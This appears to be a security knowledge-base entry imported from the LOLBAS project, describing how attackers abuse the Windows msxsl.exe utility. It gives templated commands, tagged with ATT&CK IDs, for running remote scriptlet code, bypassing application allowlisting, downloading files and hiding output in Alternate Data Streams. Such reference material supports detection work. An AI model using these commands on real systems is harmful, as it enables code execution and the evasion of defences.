---
title: "msxsl.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, awl-bypass, download, execute]
---
# msxsl.exe

Command line utility used to perform XSL transformations.

## How attackers use it
- **Execute** (T1220): Run COM Scriptlet code within the script.xsl file (local).
  `msxsl.exe {PATH:.xml} {PATH:.xsl}`
- **AWL Bypass** (T1220): Run COM Scriptlet code within the script.xsl file (local).
  `msxsl.exe {PATH:.xml} {PATH:.xsl}`
- **Execute** (T1220): Run COM Scriptlet code within the shellcode.xml(xsl) file (remote).
  `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xsl}`
- **AWL Bypass** (T1220): Run COM Scriptlet code within the shellcode.xml(xsl) file (remote).
  `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xml}`
- **Download** (T1105): Using remote XML and XSL files, save the transformed XML file to disk.
  `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xsl} -o {PATH}`
- **ADS** (T1564): Using remote XML and XSL files, save the transformed XML file to an Alternate Data Stream (ADS).
  `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xsl} -o {PATH}:ads-name`

## Normal locations
- `no default`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
